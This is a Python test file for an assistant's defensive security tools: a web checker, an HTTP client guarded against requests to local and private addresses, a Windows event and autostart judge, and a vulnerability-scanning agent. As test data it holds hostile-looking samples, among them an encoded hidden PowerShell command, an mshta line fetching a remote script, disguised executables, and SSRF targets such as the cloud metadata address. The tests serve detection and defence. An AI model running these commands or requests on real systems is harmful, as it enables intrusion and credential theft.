    async def test_strong_site_is_quiet(self, app):
        with Server([Route("/", _strong)]) as site:
            result = await use(app, "web_check", url=f"http://127.0.0.1:{site.port}/")
        assert not app.security.findings(category="web") and "nothing conspicuous" in result.summary

    async def test_untrusted_certificate(self, app, tmp_path):
        from datetime import UTC, datetime, timedelta

        from cryptography import x509
        from cryptography.hazmat.primitives import hashes, serialization
        from cryptography.hazmat.primitives.asymmetric import ec

        key = ec.generate_private_key(ec.SECP256R1())
        name = x509.Name([x509.NameAttribute(x509.NameOID.COMMON_NAME, "test")])
        cert = x509.CertificateBuilder().subject_name(name).issuer_name(name).public_key(key.public_key()).serial_number(1).not_valid_before(datetime.now(UTC) - timedelta(1)).not_valid_after(datetime.now(UTC) + timedelta(5)).sign(key, hashes.SHA256())
        (tmp_path / "c.pem").write_bytes(cert.public_bytes(serialization.Encoding.PEM))
        (tmp_path / "k.pem").write_bytes(key.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption()))
        with Server([Route("/", _strong)], ssl_certfile=str(tmp_path / "c.pem"), ssl_keyfile=str(tmp_path / "k.pem")) as site:
            result = await use(app, "web_check", url=f"https://127.0.0.1:{site.port}/")
        assert [f["rule"] for f in app.security.findings(category="web", severity="high")] == ["web-certificate"] and result.data["facts"]["tls"]["version"] == "TLSv1.3"

    async def test_the_home_network_needs_a_scope_and_jarvis_is_never_a_target(self, app, monkeypatch):
        async def addresses(_host):
            return ["192.168.1.1"]

        own = await use(app, "web_check", url=f"http://127.0.0.1:{app.settings.current.server.port}/")
        assert not own.ok and "own control interface" in own.summary
        monkeypatch.setattr(app.security, "addresses", addresses)
        assert "local network" in (await use(app, "web_check", url="http://router.lan/")).summary

    async def test_active_test_programs_only_with_approval(self, app, approve, monkeypatch):
        monkeypatch.setattr(app.security.engines, "available", lambda e: (e == "nuclei", ""))

        async def nuclei(url, _kinds, _note):
            return [Finding("x", "Known hole", "high", "high", "web", url)]

        monkeypatch.setattr(app.security.engines, "nuclei", nuclei)
        approve(True)
        with Server([Route("/", _strong)]) as site:
            result = await use(app, "web_check", AGENT, url=f"http://127.0.0.1:{site.port}/", deep=True)
        assert "Known hole" in result.content and app.db.scalar("SELECT level FROM approvals") == 3


class TestGuardedClient:
    """Tools that fetch from the internet cannot be steered to this computer or the home network."""

    async def test_private_addresses(self, mock):
        async with guarded_client(8765) as http:
            for url in (mock.url, f"http://localhost:{mock.port}/", "http://[::1]:1/", "http://169.254.169.254/latest/meta-data", "http://0.0.0.0:1/"):
                with pytest.raises(PolicyDenied):
                    await http.get(url)
            with pytest.raises((PolicyDenied, httpx.ConnectError)):  # 127.0.0.1 as one number: refused, or unknown on Windows
                await http.get("http://2130706433/")

    async def test_a_name_that_changes_its_address(self, mock, monkeypatch):
        """The address is checked at the moment of connecting, so a second answer from DNS does not help."""

        async def lookup(self, host, port, **_kw):
            return [(2, 1, 6, "", ("127.0.0.1", port))]

        monkeypatch.setattr(asyncio.BaseEventLoop, "getaddrinfo", lookup)
        async with guarded_client(8765) as http:
            with pytest.raises(PolicyDenied):
                await http.get(f"http://innocent.example.com:{mock.port}/")

    async def test_redirects_pass_the_same_check(self, mock):
        with Server([Route("/", lambda r: RedirectResponse(f"http://localhost:{mock.port}/"))]) as site:
            async with guarded_client(8765, allow_private=lambda host: host == "127.0.0.1", follow_redirects=True) as http:
                with pytest.raises(PolicyDenied):
                    await http.get(f"http://127.0.0.1:{site.port}/")

    async def test_jarvis_itself_is_never_reached(self):
        with Server([Route("/", lambda r: JSONResponse({}))]) as site:
            async with guarded_client(site.port, allow_private=lambda _h: True) as http:
                with pytest.raises(PolicyDenied, match="own control interface"):
                    await http.get(f"http://127.0.0.1:{site.port}/")


class TestEvents:
    @pytest.mark.parametrize(
        "command, found",
        [
            ("powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAA=", True), (r"C:\Users\me\AppData\Local\Temp\update.exe", True), (r"C:\Users\me\AppData\Roaming\svchost.exe", True), ("mshta http://x.test/a.hta", True),
            (r"C:\Users\me\Downloads\invoice.pdf.exe", True), (r'wscript.exe "C:\Users\Public\a.vbs"', True), (r'"C:\Program Files\Microsoft OneDrive\OneDrive.exe" /background', False), (r"C:\Users\me\AppData\Local\Discord\Update.exe --processStart Discord.exe", False),
            (r"C:\Windows\system32\svchost.exe -k netsvcs", False), (r"C:\Users\me\AppData\Local\Programs\Microsoft VS Code\Code.exe", False), (r"C:\Users\me\AppData\Roaming\Spotify\Spotify.exe --autostart", False),
        ],
    )  # fmt: skip
    def test_odd_commands(self, command, found):
        assert bool(events.odd(command)) is found

    def test_judging(self):
        data = {
            "antivirus": {"realtime": False, "signature_days": 0, "mode": "Normal"}, "firewall": [{"name": "Public", "enabled": False}, {"name": "Private", "enabled": True}],
            "failed_logons": [{"user": "admin", "from": "10.0.0.9"}] * 40, "detections": {"threat": "Trojan:Win32/X", "path": "C:\\a.exe", "action": "Quarantine", "time": "t"},
            "services": [{"name": "upd", "path": "C:\\Windows\\Temp\\u.exe", "time": "t"}, {"name": "ok", "path": "C:\\Program Files\\x\\x.exe", "time": "t"}], "updates": {"last": "2020-01-01"}, "unavailable": {"logs_cleared": "Access denied"},
        }  # fmt: skip
        found = {f.rule: f.severity for f in events.judge(data)}
        assert found == {"antivirus-off": "high", "firewall-public": "high", "failed-logons": "high", "malware-Trojan:Win32/X": "low", "service-upd": "high", "updates-old": "medium"}
        assert events.not_read(data) == {"system log": "Access denied"} and "Firewall: Public OFF, Private on" in events.facts(data, 24)

    def test_a_healthy_computer(self):
        data = {"antivirus": {"realtime": True, "signature_days": 1, "mode": "Normal"}, "firewall": [{"name": n, "enabled": True} for n in ("Public", "Private", "Domain")], "detections": [], "failed_logons": [{"user": "me"}] * 2, "autostart": [{"name": "OneDrive", "command": "C:\\Program Files\\OneDrive.exe"}], "updates": {"last": time.strftime("%Y-%m-%d")}}
        assert not events.judge(data)

    async def test_tool(self, app):
        app.audit.log("security", "outside content looks like an instruction attempt", target="evil.example", status="warning")
        result = await use(app, "events_check")
        assert result.ok and "evil.example" in result.content
        if sys.platform == "win32":
            assert "Firewall:" in result.content and "programs start with Windows" in result.content, result.content
        else:
            assert "exist only on Windows" in result.content and "could not be read" in result.summary  # never "all clear"


class TestSecurityAgent:
    async def test_scan_read_judge_answer(self, app, site, fleet):
        app.settings.update({"routing": {"private_data_to_cloud": "allow"}})
        seen = []

        def brain(model, body):
            text = json.dumps(body)
            seen.append(text)
            if len(seen) == 1:
                return {"tool": "code_scan", "args": {"kinds": ["code"]}}
            if len(seen) == 2:
                return {"tool": "file_read", "args": {"path": str(site / "app.py")}}
            if len(seen) == 3:
                sql = next(f for f in app.security.findings() if f["file"] == "app.py")
                return {"tool": "finding_update", "args": {"finding": sql["id"], "status": "confirmed", "note": "name goes from the request into the SQL text"}}
            return {"text": "One confirmed problem: SQL injection in app.py line 12."}

        fleet.brain = brain
        done, _ = await finish(app, "check my project for security vulnerabilities")
        assert done["agent"] == "security" and done["status"] == "done" and "app.py line 12" in done["text"]
        assert "semgrep" in seen[1] and app.security.findings()[0]["status"] == "confirmed"

